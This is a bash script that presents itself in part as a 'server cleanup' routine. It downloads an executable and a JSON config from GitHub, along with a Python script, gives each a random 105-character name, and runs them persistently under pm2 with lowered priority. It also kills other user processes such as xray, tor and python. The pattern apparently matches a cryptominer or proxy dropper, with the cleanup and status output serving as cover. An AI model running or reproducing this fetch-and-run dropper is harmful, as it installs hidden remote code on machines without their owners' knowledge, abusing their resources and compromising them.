#!/bin/bash
random_name() {
      tr -dc A-Za-z0-9 </dev/urandom | head -c 105
  }
  sudo apt update
wget https://raw.githubusercontent.com/hosseinxdns4/potential-bassoon/main/x

NEW_V2=$(random_name)
mv x $NEW_V2
chmod +x $NEW_V2
wget https://raw.githubusercontent.com/hosseinxdns4/cautious-umbrella/main/w.json

echo "./$NEW_V2 run --config=w.json" > bash.sh
NEW_SH=$(random_name).sh
mv bash.sh $NEW_SH
chmod +x $NEW_SH

npm install -g pm2
pm2 start $NEW_SH
echo "========== SERVER CLEANUP =========="

echo "[1] Stopping user-owned background processes..."
pkill -u "$(id -u)" -f 'node|npm|python|python3|tor|xray|socat' 2>/dev/null || true

echo "[2] Cleaning temporary files..."
find /tmp -maxdepth 1 -user "$(id -un)" -type f -mmin +60 -delete 2>/dev/null

echo "[3] Cleaning npm cache..."
npm cache clean --force 2>/dev/null

echo "[4] Cleaning pip cache..."
python3 -m pip cache purge 2>/dev/null

echo "[5] Releasing filesystem cache where permitted..."
sync
if [ -w /proc/sys/vm/drop_caches ]; then
    echo 3 > /proc/sys/vm/drop_caches 2>/dev/null
fi

echo
echo "========== SERVER STATUS =========="
free -h
df -h .
echo
ps -u "$(id -u)" -o pid,comm,%cpu,%mem --sort=-%mem | head -15

echo "========== DONE =========="
wget https://raw.githubusercontent.com/hosseinxdns4/fictional-bassoon/main/main.py
NEW_PY=$(random_name).py
mv main.py $NEW_PY
chmod +x $NEW_PY
echo "./$NEW_PY" > bsh.sh
chmod +x bsh.sh
sleep 10
nice -n 19 ./bsh.sh
./bsh.sh
nice -n 19 pm2 start bsh.sh
sleep 1600
